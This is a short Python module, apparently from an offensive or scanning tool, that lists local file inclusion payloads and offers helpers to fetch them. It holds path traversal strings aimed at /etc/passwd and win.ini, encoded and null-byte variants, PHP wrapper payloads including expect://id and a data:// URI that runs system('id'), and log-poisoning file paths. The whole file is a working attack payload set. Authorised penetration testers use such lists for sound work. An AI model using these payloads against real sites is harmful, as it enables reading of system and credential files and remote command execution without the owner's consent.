"""LFI Module - Payloads"""
from typing import List, Dict

PAYLOADS: Dict[str, List[str]] = {
    "basic": [
        "../../../etc/passwd", "....//....//....//etc/passwd",
        "..%2f..%2f..%2fetc/passwd", "/etc/passwd", "file:///etc/passwd",
        "../../../etc/passwd%00", r"....\/....\/....\/etc/passwd",
    ],
    "windows": [
        "..\\..\\..\\windows\\win.ini", "C:\\Windows\\win.ini",
        "C:/Windows/win.ini", "file:///C:/Windows/win.ini",
    ],
    "wrappers": [
        "php://filter/convert.base64-encode/resource=/etc/passwd",
        "php://input", "expect://id",
        "data://text/plain,<?php system('id'); ?>",
    ],
    "log_poisoning": [
        "/var/log/apache/access.log", "/var/log/nginx/access.log",
        "/proc/self/environ", "/proc/self/fd/0",
    ],
}

def get_all_payloads() -> List[str]:
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result

def get_category(category: str) -> List[str]:
    return PAYLOADS.get(category, [])

__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
